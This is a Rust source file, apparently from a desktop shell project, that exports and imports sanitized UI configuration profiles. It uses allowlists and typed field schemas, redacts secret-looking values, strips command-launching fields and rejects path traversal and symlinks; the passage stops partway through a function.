//! Pure-Rust NFUA OS 5.0 "Take Your Home Anywhere" 1-File Portable Profile Engine.
//!
//! Exports, previews, and atomically imports user-facing NFUA OS personality
//! configurations under `<config_root>/nfua/` into a single sanitized JSON snapshot
//! (`NfuaPortableProfile`, `schema_version = 1`), strictly allowlisted to UI/shell
//! configs with zero secrets/tokens/passwords/cookies/SSH keys.
//!
//! Inside each allowlisted file only a typed list of portable fields travels (see
//! `section_schema`). Fields that start programs (taskbar shutdown/restart overrides, pinned
//! taskbar entries, desktop click commands) are never exported, and an import always keeps
//! their local values.

use std::collections::BTreeMap;
use std::env;
use std::fs::{self, File, OpenOptions};
use std::io::{self, Read, Write};
use std::os::fd::AsRawFd;
use std::os::unix::fs::{MetadataExt, OpenOptionsExt, PermissionsExt};
use std::path::{Component, Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicU64, Ordering};

use nfua_common_rs::config;
use nfua_common_rs::i18n;
use nfua_common_rs::modern_ui::ModernPaletteId;
use nfua_common_rs::paths::{self, InstallKind};
use nfua_common_rs::theme::{self as shell_theme};
use nfua_common_rs::themes_gallery;
use serde::{Deserialize, Serialize};
use serde_json::{json, Map, Value};

use crate::fmt_util;
use crate::safety;

pub const SCHEMA_VERSION: u32 = 1;
pub const MAX_PROFILE_BYTES: u64 = 16 * 1024 * 1024;
pub const RELOAD_DAEMONS: &[&str] = &[
    "nfua-desktop",
    "nfua-taskbar",
    "nfua-startmenu",
    "nfua-wm",
];

static BAK_TMP_SEQ: AtomicU64 = AtomicU64::new(0);

/// Strict allowlist of user-facing NFUA OS personality JSON files under `<config_root>/nfua/`.
///
/// Secrets, keyrings, tokens, passwords, SSH keys, browser cookies, calendar URLs, and
/// backup repository credentials are intentionally excluded by design.
pub const ALLOWLISTED_CONFIGS: &[&str] = &[
    "shell/theme.json",
    "shell/fonts.json",
    "shell/font-roles.json",
    "shell/region.json",
    "shell/scale.json",
    "frames/config.json",
    "desktop/config.json",
    "taskbar/config.json",
    "startmenu/config.json",
    "startmenu/pins.json",
    "wm/config.json",
    "wm/window-memory.json",
    "locale.json",
    "keyboard.json",
    "region.json",
    "session/keyboard.json",
    "session/hotkeys.json",
    "keybinder/bindings.json",
    "keybinder/config.json",
    "keybinder/remaps.json",
    "keybinder/look.json",
    "window-memory/spots.json",
    "display-sync.json",
    "settings/display-sync.json",
];

/// Executable config sections that must be stripped from exported/imported community profiles.
pub const EXECUTABLE_SECTIONS: &[&str] = &[
    "session/hotkeys.json",
    "keybinder/bindings.json",
    "keybinder/remaps.json",
];

/// Shape of one portable setting.
///
/// Every section that may travel in a profile has a typed field list ([`section_schema`]).
/// Keys that are not listed are never exported and never imported. Fields marked [`Ty::Local`]
/// start programs (or point at machine-local launchers) and always keep the value of the
/// computer the profile is imported on.
#[derive(Clone, Copy, Debug)]
enum Ty {
    Bool,
    Num,
    Str,
    /// Bool, number, string or null.
    Scalar,
    /// Array of strings.
    StrList,
    /// Array of bools / numbers / strings / nulls.
    ScalarList,
    /// Array of bare application IDs (no path, no spaces).
    IdList,
    Obj(&'static [(&'static str, Ty)]),
    /// Object with free-form keys (sensitive-looking keys are dropped).
    Map(&'static Ty),
    List(&'static Ty),
    OneOf(&'static [Ty]),
    /// Command / launcher field: never exported, never imported, the local value is kept.
    Local,
}

const MAX_STR_BYTES: usize = 4096;
const MAX_LIST_LEN: usize = 4096;

const FRAME_LOOK_FIELDS: &[(&str, Ty)] = &[
    ("corner_radius", Ty::Num),
    ("button_side", Ty::Str),
    ("button_style", Ty::Str),
    ("title_alignment", Ty::Str),
    ("accent_border", Ty::Scalar),
    ("accent_surfaces", Ty::Scalar),
    ("show_app_icon", Ty::Scalar),
    ("title_follow_accent", Ty::Scalar),
    ("window_physics", Ty::Scalar),
    ("title_active", Ty::Scalar),
    ("title_inactive", Ty::Scalar),
    ("title_height", Ty::Num),
    ("border", Ty::Num),
    ("border_color", Ty::Scalar),
    ("text_active", Ty::Scalar),
    ("text_inactive", Ty::Scalar),
    ("close_hover", Ty::Scalar),
    ("close_pressed", Ty::Scalar),
    ("button_layout", Ty::Scalar),
    ("accent_color", Ty::Scalar),
    ("title_font", Ty::Str),
    ("title_font_size", Ty::Num),
    ("title_font_bold", Ty::Scalar),
];

const WM_FIELDS: &[(&str, Ty)] = &[
    ("focus_mode", Ty::Str),
    ("selective_composite_backend", Ty::Str),
    ("selective_composite_auto", Ty::Bool),
    ("selective_composite_classes", Ty::StrList),
    ("zone_preset", Ty::Str),
    ("titlebar_height", Ty::Num),
    ("workspaces", Ty::Num),
    ("snap_gap_px", Ty::Num),
    ("edge_magnet_px", Ty::Num),
    ("edge_snap", Ty::Bool),
    ("snap_assist", Ty::Bool),
    ("snap_bar", Ty::Bool),
    ("snap_layouts_hover", Ty::Bool),
    ("snap_resize_adjacent", Ty::Bool),
    ("shift_zones", Ty::Bool),
    ("vertical_stretch", Ty::Bool),
    ("window_memory", Ty::Bool),
    ("alt_drag", Ty::Bool),
    ("key_bindings", Ty::Bool),
    ("raw_input_hooks", Ty::Bool),
    // Frame look keys fall back to `wm/config.json` as well.
    ("corner_radius", Ty::Num),
    ("button_side", Ty::Str),
    ("button_style", Ty::Str),
    ("title_alignment", Ty::Str),
    ("accent_border", Ty::Scalar),
    ("accent_surfaces", Ty::Scalar),
    ("show_app_icon", Ty::Scalar),
    ("title_follow_accent", Ty::Scalar),
    ("window_physics", Ty::Scalar),
    ("title_active", Ty::Scalar),
];

const REGION_FIELDS: &[(&str, Ty)] = &[
    ("clock", Ty::Scalar),
    ("week_start", Ty::Scalar),
    ("country", Ty::Str),
    ("date_format", Ty::Str),
    ("date_short", Ty::Str),
    ("time_format", Ty::Str),
    ("time_short", Ty::Str),
    ("units", Ty::Str),
    ("numbers", Ty::Str),
    ("dates", Ty::Str),
    ("decimal", Ty::Str),
    ("group", Ty::Str),
    ("thousands_sep", Ty::Str),
    ("display_language", Ty::Str),
];

const THEME_FIELDS: &[(&str, Ty)] = &[
    ("apps", Ty::Str),
    ("shell", Ty::Str),
    ("mode", Ty::Str),
    ("accent", Ty::Str),
    ("ui_style", Ty::Str),
    ("app_ui_styles", Ty::Map(&Ty::Str)),
    ("modern_palette", Ty::Str),
    ("modern_colors", Ty::Map(&Ty::Str)),
    ("active_preset", Ty::Str),
    ("taskbar_bg", Ty::Scalar),
    ("taskbar_color", Ty::Scalar),
    ("corner_style", Ty::Str),
];

const FONT_ROLE: Ty = Ty::OneOf(&[Ty::Str, Ty::Obj(&[("family", Ty::Str)])]);

const TASKBAR_FIELDS: &[(&str, Ty)] = &[
    ("style", Ty::Str),
    ("alignment", Ty::Str),
    ("size", Ty::Str),
    ("edge", Ty::Str),
    ("rows", Ty::Num),
    ("vertical_width", Ty::Num),
    ("height", Ty::Num),
    ("locked", Ty::Bool),
    ("autohide", Ty::Bool),
    ("hard_edge", Ty::Bool),
    ("accent", Ty::Bool),
    ("small_buttons", Ty::Bool),
    ("items", Ty::StrList),
    // Pinned entries are launched (a path or a bare program name runs as is).
    ("pinned", Ty::Local),
    ("taskbar_bg", Ty::Scalar),
    ("taskbar_color", Ty::Scalar),
    (
        "search",
        Ty::Obj(&[
            ("mode", Ty::Str),
            ("box_width", Ty::Num),
            ("box_text", Ty::Str),
        ]),
    ),
    ("taskview", Ty::Obj(&[("shown", Ty::Bool)])),
    (
        "tasks",
        Ty::Obj(&[
            ("pinned", Ty::Local),
            ("combine", Ty::Str),
            ("indicator", Ty::Str),
            ("running_style", Ty::Str),
            ("middle_click", Ty::Str),
            ("badges", Ty::Bool),
            ("this_workspace_only", Ty::Bool),
            ("super_number_keys", Ty::Bool),
            ("hover_list", Ty::Bool),
            ("previews", Ty::Bool),
            (
                "wall",
                Ty::OneOf(&[Ty::Bool, Ty::Obj(&[("grace_ms", Ty::Num)])]),
            ),
            ("hover_delay_ms", Ty::Num),
            ("hover_hide_ms", Ty::Num),
            ("spring_ms", Ty::Num),
            ("drag_threshold", Ty::Num),
            ("wall_grace_ms", Ty::Num),
            ("gap", Ty::Num),
            ("icon_size", Ty::Num),
        ]),
    ),
    (
        "start",
        Ty::Obj(&[
            ("logo", Ty::Scalar),
            ("width", Ty::Num),
            ("tooltip", Ty::Str),
            ("glow_colour", Ty::Str),
            ("glow_strength", Ty::Num),
            ("glow_pulse", Ty::Bool),
            ("preset_glow", Ty::Bool),
            ("hover_effect", Ty::Str),
            ("logo_pattern", Ty::Str),
            ("logo_colours", Ty::Str),
            ("logo_effects", Ty::Bool),
            ("logo_low_contrast", Ty::Str),
            ("logo_privacy", Ty::Bool),
            ("logo_camera", Ty::Bool),
            ("logo_clock", Ty::Bool),
            ("logo_clock_centre", Ty::Str),
            ("logo_clock_done", Ty::StrList),
            ("logo_clock_step", Ty::Num),
            ("logo_clock_tick", Ty::Str),
            ("logo_gap", Ty::Num),
            ("logo_off", Ty::Scalar),
            ("clock_file", Ty::Str),
            (
                "logo_rules",
                Ty::List(&Ty::Obj(&[
                    ("trigger", Ty::Str),
                    ("state", Ty::Str),
                    ("ignore", Ty::StrList),
                    ("path", Ty::Str),
                    ("key", Ty::Str),
                ])),
            ),
            (
                "logo_states",
                Ty::Map(&Ty::Map(&Ty::OneOf(&[Ty::Scalar, Ty::ScalarList, Ty::StrList]))),
            ),
        ]),
    ),
    ("colors", Ty::Map(&Ty::Scalar)),
    (
        "tray",
        Ty::Obj(&[
            ("show_all", Ty::Bool),
            ("new_icons", Ty::Str),
            ("shown", Ty::StrList),
            ("order", Ty::StrList),
            ("pitch", Ty::Num),
            ("icon_size", Ty::Num),
        ]),
    ),
    ("peek", Ty::Obj(&[("use_peek", Ty::Bool), ("width", Ty::Num)])),
    (
        "drives",
        Ty::Obj(&[("enabled", Ty::Bool), ("autoplay", Ty::Str)]),
    ),
    (
        "volume",
        Ty::Obj(&[
            ("step", Ty::Num),
            ("boost_max", Ty::Num),
            ("media_keys", Ty::Bool),
            ("osd", Ty::Bool),
            ("max", Ty::Num),
        ]),
    ),
    (
        "clock",
        Ty::Obj(&[
            ("time", Ty::Str),
            ("date", Ty::Str),
            ("week_start", Ty::Scalar),
            ("seconds", Ty::Bool),
        ]),
    ),
    (
        "solarclock",
        Ty::Obj(&[
            ("lat", Ty::Scalar),
            ("lon", Ty::Scalar),
            ("refresh", Ty::Num),
            ("sky_width", Ty::Num),
            ("sky_height", Ty::Num),
        ]),
    ),
    ("system_icons", Ty::Map(&Ty::Bool)),
    ("battery", Ty::Obj(&[("show_percent", Ty::Bool)])),
    ("layout", Ty::Obj(&[("labels", Ty::Map(&Ty::Str))])),
    // Shutdown / restart command overrides are run by the Ctrl+Alt+Del screen.
    ("power", Ty::Obj(&[("shutdown", Ty::Local), ("restart", Ty::Local)])),
];

const DESKTOP_FIELDS: &[(&str, Ty)] = &[
    (
        "wallpaper",
        Ty::Obj(&[
            ("mode", Ty::Str),
            ("style", Ty::Str),
            ("image", Ty::Str),
            ("color", Ty::Str),
            (
                "slideshow",
                Ty::Obj(&[
                    ("folder", Ty::Str),
                    ("interval_min", Ty::Num),
                    ("shuffle", Ty::Bool),
                ]),
            ),
            ("live", Ty::Str),
            ("live_fps", Ty::Num),
            ("live_speed", Ty::Num),
            ("live_color", Ty::Str),
            ("pause_on_covered", Ty::Bool),
            ("pause_on_battery", Ty::Bool),
            ("pause_in_games", Ty::Bool),
            ("solar_orbits", Ty::Bool),
            ("solar_asteroids", Ty::Bool),
        ]),
    ),
    ("wallpaper_hue_shift", Ty::Str),
    ("wallpaper_history", Ty::StrList),
    (
        "screensaver",
        Ty::Obj(&[("minutes", Ty::Num), ("scene", Ty::Str)]),
    ),
    ("special", Ty::Map(&Ty::Bool)),
    ("special_names", Ty::Map(&Ty::Str)),
    ("show_icons", Ty::Bool),
    ("auto_arrange", Ty::Bool),
    ("align_to_grid", Ty::Bool),
    ("hide_duplicates", Ty::Bool),
    ("thumbnails", Ty::Bool),
    ("drop_text", Ty::Bool),
    ("shortcut_arrow", Ty::Bool),
    ("single_click", Ty::Bool),
    ("icon_size", Ty::Num),
    ("sort", Ty::ScalarList),
    ("margin", Ty::ScalarList),
    ("grid", Ty::Map(&Ty::ScalarList)),
    (
        "label",
        Ty::Obj(&[
            ("font", Ty::Str),
            ("size_pt", Ty::Scalar),
            ("smooth", Ty::Bool),
            ("shadow", Ty::Bool),
            ("lines", Ty::Num),
            ("line_height", Ty::Num),
            ("letter_spacing", Ty::Num),
        ]),
    ),
    // The desktop folder shows (and double-click runs) launchers of this computer.
    ("desktop_dir", Ty::Local),
    // `nfua-desktop` runs these through `sh -c`.
    ("middle_click", Ty::Local),
    ("display_settings", Ty::Local),
];

const STARTMENU_FIELDS: &[(&str, Ty)] = &[
    ("layout", Ty::Str),
    ("left_theme", Ty::Str),
    ("category_icons", Ty::Scalar),
    ("size_preset", Ty::Str),
    ("size", Ty::Str),
    ("font_role", Ty::Str),
    ("power_button", Ty::Str),
    ("modern_show_recent", Ty::Bool),
    ("show_recent", Ty::Bool),
    ("hover_ms", Ty::Num),
    ("home_max", Ty::Num),
    ("home_rows", Ty::Num),
    ("recent_count", Ty::Num),
    ("width", Ty::Num),
    ("right_width", Ty::Num),
    ("height", Ty::Num),
    ("row_height", Ty::Num),
    ("icon_size", Ty::Num),
    ("font_px", Ty::Num),
    // Installed-app IDs only; the Start menu looks them up in its own catalog.
    ("pinned", Ty::IdList),
    ("hidden", Ty::IdList),
    ("all_order", Ty::IdList),
    (
        "pinned_folders",
        Ty::List(&Ty::Obj(&[
            ("id", Ty::Str),
            ("name", Ty::Str),
            ("apps", Ty::IdList),
        ])),
    ),
    ("folder_order", Ty::Map(&Ty::IdList)),
];

/// Typed field list of a portable section; `None` means nothing in it travels.
fn section_schema(section: &str) -> Option<&'static [(&'static str, Ty)]> {
    Some(match section {
        "shell/theme.json" => THEME_FIELDS,
        "shell/fonts.json" => &[
            ("smoothing", Ty::Scalar),
            ("hinting", Ty::Scalar),
            ("ui_size", Ty::Scalar),
        ],
        "shell/font-roles.json" => &[
            ("ui", FONT_ROLE),
            ("mono", FONT_ROLE),
            ("serif", FONT_ROLE),
            ("symbol", FONT_ROLE),
            ("title", FONT_ROLE),
            ("heading", FONT_ROLE),
        ],
        "shell/region.json" | "region.json" => REGION_FIELDS,
        "shell/scale.json" => &[("scale", Ty::Scalar)],
        "frames/config.json" => FRAME_LOOK_FIELDS,
        "desktop/config.json" => DESKTOP_FIELDS,
        "taskbar/config.json" => TASKBAR_FIELDS,
        "startmenu/config.json" => STARTMENU_FIELDS,
        "wm/config.json" => WM_FIELDS,
        "wm/window-memory.json" => &[(
            "windows",
            Ty::Map(&Ty::Obj(&[
                ("x", Ty::Num),
                ("y", Ty::Num),
                ("w", Ty::Num),
                ("h", Ty::Num),
                ("used", Ty::Num),
            ])),
        )],
        "locale.json" => &[
            ("locale", Ty::Str),
            ("language", Ty::Str),
            ("code", Ty::Str),
        ],
        "session/keyboard.json" => &[
            ("layouts", Ty::OneOf(&[Ty::StrList, Ty::Str])),
            ("variants", Ty::OneOf(&[Ty::StrList, Ty::Str])),
            ("options", Ty::OneOf(&[Ty::StrList, Ty::Str])),
            ("model", Ty::Str),
            ("switch", Ty::Str),
        ],
        "keybinder/look.json" => &[("theme", Ty::Str)],
        "settings/display-sync.json" => &[("pin_fastest_sync", Ty::Bool)],
        _ => return None,
    })
}

fn field_ty(fields: &[(&str, Ty)], key: &str) -> Option<Ty> {
    fields.iter().find(|(n, _)| *n == key).map(|(_, t)| *t)
}

fn is_safe_app_id(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 255
        && s != "."
        && s != ".."
        && s
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '+' | '@'))
}

fn filter_list(arr: &Value, keep: impl Fn(&Value) -> bool) -> Option<Value> {
    let a = arr.as_array()?;
    Some(Value::Array(
        a.iter()
            .filter(|v| keep(v))
            .take(MAX_LIST_LEN)
            .cloned()
            .collect(),
    ))
}

fn is_plain_scalar(v: &Value) -> bool {
    match v {
        Value::String(s) => s.len() <= MAX_STR_BYTES,
        Value::Bool(_) | Value::Number(_) | Value::Null => true,
        _ => false,
    }
}

/// Keep only the portable, well-typed part of `v`.
fn portable_value(ty: Ty, v: &Value) -> Option<Value> {
    match ty {
        Ty::Local => None,
        Ty::Bool => v.is_boolean().then(|| v.clone()),
        Ty::Num => v.is_number().then(|| v.clone()),
        Ty::Str => v
            .as_str()
            .filter(|s| s.len() <= MAX_STR_BYTES)
            .map(|_| v.clone()),
        Ty::Scalar => is_plain_scalar(v).then(|| v.clone()),
        Ty::StrList => filter_list(v, |e| e.as_str().is_some_and(|s| s.len() <= MAX_STR_BYTES)),
        Ty::ScalarList => filter_list(v, is_plain_scalar),
        Ty::IdList => filter_list(v, |e| e.as_str().is_some_and(is_safe_app_id)),
        Ty::Obj(fields) => portable_object(fields, v),
        Ty::Map(inner) => {
            let m = v.as_object()?;
            let mut out = Map::new();
            for (k, child) in m {
                if k.is_empty() || k.len() > 255 || is_sensitive_map_key(k) {
                    continue;
                }
                if let Some(c) = portable_value(*inner, child) {
                    out.insert(k.clone(), c);
                }
            }
            Some(Value::Object(out))
        }
        Ty::List(inner) => {
            let a = v.as_array()?;
            Some(Value::Array(
                a.iter()
                    .filter_map(|e| portable_value(*inner, e))
                    .take(MAX_LIST_LEN)
                    .collect(),
            ))
        }
        Ty::OneOf(options) => options.iter().find_map(|t| portable_value(*t, v)),
    }
}

fn portable_object(fields: &[(&str, Ty)], v: &Value) -> Option<Value> {
    let m = v.as_object()?;
    let mut out = Map::new();
    for (k, child) in m {
        let Some(ty) = field_ty(fields, k) else {
            continue;
        };
        match portable_value(ty, child) {
            // A group left empty (only command fields in it) is not carried at all.
            Some(Value::Object(m)) if m.is_empty() => {}
            Some(c) => {
                out.insert(k.clone(), c);
            }
            None => {}
        }
    }
    Some(Value::Object(out))
}

/// The part of a local config that a profile never replaces: command fields and keys the
/// profile format does not know.
fn local_only_object(fields: &[(&str, Ty)], v: &Map<String, Value>) -> Map<String, Value> {
    let mut out = Map::new();
    for (k, child) in v {
        match field_ty(fields, k) {
            None | Some(Ty::Local) => {
                out.insert(k.clone(), child.clone());
            }
            Some(Ty::Obj(sub)) => {
                if let Some(obj) = child.as_object() {
                    let rest = local_only_object(sub, obj);
                    if !rest.is_empty() {
                        out.insert(k.clone(), Value::Object(rest));
                    }
                }
            }
            Some(_) => {}
        }
    }
    out
}

fn deep_merge(base: &mut Map<String, Value>, add: Map<String, Value>) {
    for (k, v) in add {
        match (base.get_mut(&k), v) {
            (Some(Value::Object(dst)), Value::Object(src)) => deep_merge(dst, src),
            (_, v) => {
                base.insert(k, v);
            }
        }
    }
}

/// Portable part of a section value, or `None` when nothing in it may travel.
fn portable_section(section: &str, val: &Value) -> Option<Map<String, Value>> {
    let fields = section_schema(section)?;
    match portable_object(fields, val)? {
        Value::Object(m) if !m.is_empty() => Some(m),
        _ => None,
    }
}

/// Final content of `section` after an import: the local command fields and unknown keys stay,
/// every portable field comes from the profile.
fn merged_section(
    section: &str,
    local: Option<&Value>,
    portable: Map<String, Value>,
) -> Map<String, Value> {
    let fields = section_schema(section).unwrap_or(&[]);
    let mut out = local
        .and_then(Value::as_object)
        .map(|m| local_only_object(fields, m))
        .unwrap_or_default();
    deep_merge(&mut out, portable);
    out
}

const SENSITIVE_KEYS: &[&str] = &[
    "password",
    "passwd",
    "secret",
    "client_secret",
    "token",
    "access_token",
    "refresh_token",
    "api_key",
    "private_key",
    "cookie",
    "cookies",
    "session_cookie",
    "auth_token",
    "authorization",
    "bearer",
];

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProfileSummary {
    pub schema_version: u32,
    pub exported_at: String,
    pub theme_name: String,
    pub theme_mode: String,
    pub ui_style: String,
    pub accent: String,
    pub language: String,
    pub language_code: String,
    pub wallpaper_mode: String,
    pub section_count: usize,
    pub sections: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct NfuaPortableProfile {
    pub schema_version: u32,
    pub exported_at: String,
    pub summary: ProfileSummary,
    pub configs: BTreeMap<String, Value>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProfileImportReport {
    pub schema_version: u32,
    pub imported_at: String,
    pub applied_sections: Vec<String>,
    pub applied_count: usize,
    pub backed_up_sections: Vec<String>,
    pub backup_files: Vec<String>,
    pub reloaded_daemons: Vec<String>,
    pub summary: ProfileSummary,
}

fn is_sensitive_key(k: &str) -> bool {
    let lower = k.trim().to_ascii_lowercase();
    if SENSITIVE_KEYS.contains(&lower.as_str()) {
        return true;
    }
    if matches!(
        lower.as_str(),
        "keyboard" | "keyboard_layout" | "keymap" | "key_repeat" | "key_delay"
    ) {
        return false;
    }
    const SENSITIVE_SUBSTRS: &[&str] = &[
        "token",
        "password",
        "passwd",
        "secret",
        "key",
        "cookie",
        "authorization",
        "bearer",
        "credential",
    ];
    SENSITIVE_SUBSTRS.iter().any(|pat| lower.contains(pat))
}

/// Free-form map keys (colour slots, labels, window classes) that look like secrets are dropped;
/// the two keypad colour slots of the modern palette are known to be harmless.
fn is_sensitive_map_key(k: &str) -> bool {
    !matches!(k, "key_num" | "key_op") && is_sensitive_key(k)
}

fn is_sensitive_value(s: &str) -> bool {
    let lower = s.trim().to_ascii_lowercase();
    lower.starts_with("bearer ")
        || lower.starts_with("authorization:")
        || lower.contains("bearer ")
        || lower.contains("-----begin ")
}

/// Validate a section key from a portable profile against traversal, absolute paths,
/// invalid characters, and the strict personality config allowlist.
pub fn validate_section_key(key: &str) -> Result<(), String> {
    if key.is_empty() {
        return Err("empty config section key".to_string());
    }
    if key.contains('\0') || key.contains('\\') {
        return Err(format!("invalid character in config section key: {key:?}"));
    }
    if key.starts_with('/') {
        return Err(format!(
            "absolute path is not allowed in config section key: {key:?}"
        ));
    }
    for comp in Path::new(key).components() {
        match comp {
            Component::Normal(_) => {}
            Component::ParentDir
            | Component::CurDir
            | Component::RootDir
            | Component::Prefix(_) => {
                return Err(format!(
                    "path traversal or invalid component in config section key: {key:?}"
                ));
            }
        }
    }
    if !ALLOWLISTED_CONFIGS.contains(&key) {
        return Err(format!(
            "config section {key:?} is not in the NFUA OS personality allowlist"
        ));
    }
    Ok(())
}

fn validate_json_strings(val: &Value) -> Result<(), String> {
    match val {
        Value::String(s) => {
            if s.contains('\0') {
                return Err("config string value contains NUL byte".to_string());
            }
            Ok(())
        }
        Value::Array(arr) => {
            for item in arr {
                validate_json_strings(item)?;
            }
            Ok(())
        }
        Value::Object(map) => {
            for (k, v) in map {
                if k.contains('\0') {
                    return Err("config object key contains NUL byte".to_string());
                }
                validate_json_strings(v)?;
            }
            Ok(())
        }
        _ => Ok(()),
    }
}

fn clean_home_prefixes(home_dir: &Path) -> Vec<String> {
    let mut list: Vec<String> = Vec::new();
    let mut push_cand = |p: &Path| {
        let s = p.to_string_lossy().trim_end_matches('/').to_string();
        if !s.is_empty() && s != "/" && !list.contains(&s) {
            list.push(s);
        }
    };
    push_cand(home_dir);
    let lenient = safety::realpath_lenient(home_dir);
    push_cand(&lenient);
    if let Ok(canon) = fs::canonicalize(home_dir) {
        push_cand(&canon);
    }
    list.sort_by_key(|a| std::cmp::Reverse(a.len()));
    list
}

fn sanitize_value_for_export(val: &mut Value, home_prefixes: &[String]) {
    match val {
        Value::String(s) => {
            if is_sensitive_value(s) {
                s.clear();
                return;
            }
            for hp in home_prefixes {
                if s == hp {
                    *s = "~".to_string();
                    break;
                }
                if let Some(rest) = s.strip_prefix(hp.as_str()) {
                    if rest.starts_with('/') {
                        *s = format!("~{rest}");
                        break;
                    }
                }
            }
        }
        Value::Array(arr) => {
            for item in arr {
                sanitize_value_for_export(item, home_prefixes);
            }
        }
        Value::Object(map) => {
            let drop_keys: Vec<String> = map
                .iter()
                .filter(|(_, v)| v.as_str().is_some_and(is_sensitive_value))
                .map(|(k, _)| k.clone())
                .collect();
            for k in drop_keys {
                map.remove(&k);
            }
            for v in map.values_mut() {
                sanitize_value_for_export(v, home_prefixes);
            }
        }
        _ => {}
    }
}

fn expand_value_for_import(val: &mut Value, home_dir: &Path) {
    let home_clean = home_dir.to_string_lossy().trim_end_matches('/').to_string();
    fn rec(v: &mut Value, home_clean: &str) {
        match v {
            Value::String(s) => {
                if s == "~" {
                    *s = if home_clean.is_empty() {
                        "/".to_string()
                    } else {
                        home_clean.to_string()
                    };
                } else if let Some(rest) = s.strip_prefix("~/") {
                    *s = if home_clean.is_empty() {
                        format!("/{rest}")
                    } else {
                        format!("{home_clean}/{rest}")
                    };
                }
            }
            Value::Array(arr) => {
                for item in arr {
                    rec(item, home_clean);
                }
            }
            Value::Object(map) => {
                for child in map.values_mut() {
                    rec(child, home_clean);
                }
            }
            _ => {}
        }
    }
    rec(val, &home_clean);
}

fn ensure_no_symlinks_under(root: &Path, rel: &str) -> Result<(), String> {
    if let Ok(meta) = fs::symlink_metadata(root) {
        if meta.file_type().is_symlink() {
            return Err(format!("refusing symlink config root: {}", root.display()));
        }
    }
    let mut cur = root.to_path_buf();
    for comp in Path::new(rel).components() {
        if let Component::Normal(part) = comp {
            cur.push(part);
            if let Ok(meta) = fs::symlink_metadata(&cur) {
                if meta.file_type().is_symlink() {
                    return Err(format!(
                        "refusing symlink inside NFUA config tree: {}",
                        cur.display()
                    ));
                }
            }
        }
    }
    Ok(())
}

fn get_dotted_str<'a>(obj: &'a Map<String, Value>, dotted: &str) -> Option<&'a str> {
    if let Some(direct) = obj.get(dotted).and_then(Value::as_str) {
        return Some(direct);
    }
    config::get_in(obj, dotted).and_then(Value::as_str)
}

fn capitalize_word(s: &str) -> String {
    let mut chars = s.chars();
    match chars.next() {
        Some(c) => format!("{}{}", c.to_ascii_uppercase(), chars.as_str()),
        None => String::new(),
    }
}

/// Build a structured [`ProfileSummary`] directly from validated config contents.
pub fn summarize_configs(
    configs: &BTreeMap<String, Value>,
    exported_at: &str,
    schema_version: u32,
) -> ProfileSummary {
    let theme_obj = configs.get("shell/theme.json").and_then(Value::as_object);
    let theme_mode = theme_obj
        .and_then(|m| {
            m.get("apps")
                .or_else(|| m.get("mode"))
                .or_else(|| m.get("shell"))
                .and_then(Value::as_str)
        })
        .map(|s| {
            if s.eq_ignore_ascii_case("light") {
                "light".to_string()
            } else {
                "dark".to_string()
            }
        })
        .unwrap_or_else(|| "dark".to_string());

    let ui_style = theme_obj
        .and_then(|m| m.get("ui_style").and_then(Value::as_str))
        .and_then(shell_theme::UiStyle::from_str_opt)
        .unwrap_or(shell_theme::UiStyle::Classic)
        .as_str()
        .to_string();

    let accent = theme_obj
        .and_then(|m| m.get("accent").and_then(Value::as_str))
        .and_then(shell_theme::parse_hex)
        .unwrap_or_else(|| shell_theme::DEFAULT_ACCENT.to_string());

    let theme_name = if let Some(preset_id) = theme_obj
        .and_then(|m| m.get("active_preset"))
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        themes_gallery::find_theme(preset_id)
            .map(|p| p.name.to_string())
            .unwrap_or_else(|| preset_id.to_string())
    } else if let Some(mp) = theme_obj
        .and_then(|m| m.get("modern_palette"))
        .and_then(Value::as_str)
        .and_then(ModernPaletteId::from_str_opt)
    {
        format!("{} ({})", mp.display_name(), capitalize_word(&theme_mode))
    } else if theme_mode == "light" {
        "NFUA Light".to_string()
    } else {
        "NFUA Dark".to_string()
    };

    let raw_lang = configs
        .get("locale.json")
        .and_then(Value::as_object)
        .and_then(|m| {
            m.get("locale")
                .or_else(|| m.get("language"))
                .or_else(|| m.get("code"))
                .and_then(Value::as_str)
        })
        .or_else(|| {
            configs
                .get("shell/region.json")
                .or_else(|| configs.get("region.json"))
                .and_then(Value::as_object)
                .and_then(|m| m.get("display_language").and_then(Value::as_str))
        })
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("en");

    let (language, language_code) = if let Some(meta) = i18n::try_resolve_locale(raw_lang) {
        (
            format!("{} ({})", meta.english_name, meta.code),
            meta.code.to_string(),
        )
    } else {
        (raw_lang.to_string(), raw_lang.to_string())
    };

    let wallpaper_mode = configs
        .get("desktop/config.json")
        .and_then(Value::as_object)
        .map(|d| {
            let mode = get_dotted_str(d, "wallpaper.mode")
                .unwrap_or("")
                .trim()
                .to_ascii_lowercase();
            let live = get_dotted_str(d, "wallpaper.live").unwrap_or("").trim();
            let live_color = get_dotted_str(d, "wallpaper.live_color")
                .unwrap_or("")
                .trim();
            let color = get_dotted_str(d, "wallpaper.color").unwrap_or("").trim();

            if mode == "live" || (mode.is_empty() && !live.is_empty() && live != "off") {
                if !live.is_empty() && live != "off" {
                    if !live_color.is_empty() && live_color != "default" {
                        format!("live ({live} · {live_color})")
                    } else {
                        format!("live ({live})")
                    }
                } else {
                    "live".to_string()
                }
            } else if mode == "picture" {
                "picture".to_string()
            } else if mode == "color" {
                if !color.is_empty() {
                    format!("color ({color})")
                } else {
                    "color".to_string()
                }
            } else if !mode.is_empty() {
                mode
            } else {
                "default".to_string()
            }
        })
        .unwrap_or_else(|| "default".to_string());

    let sections: Vec<String> = configs.keys().cloned().collect();
    let section_count = sections.len();

    ProfileSummary {
        schema_version,
        exported_at: exported_at.to_string(),
        theme_name,
        theme_mode,
        ui_style,
        accent,
        language,
        language_code,
        wallpaper_mode,
        section_count,
        sections,
    }
}

fn collect_configs(config_root: &Path, home_dir: &Path) -> BTreeMap<String, Value> {
    let nfua_root = config_root.join("nfua");
    let prefixes = clean_home_prefixes(home_dir);
    let mut configs = BTreeMap::new();

    for &rel in ALLOWLISTED_CONFIGS {
        if EXECUTABLE_SECTIONS.contains(&rel) {
            continue;
        }
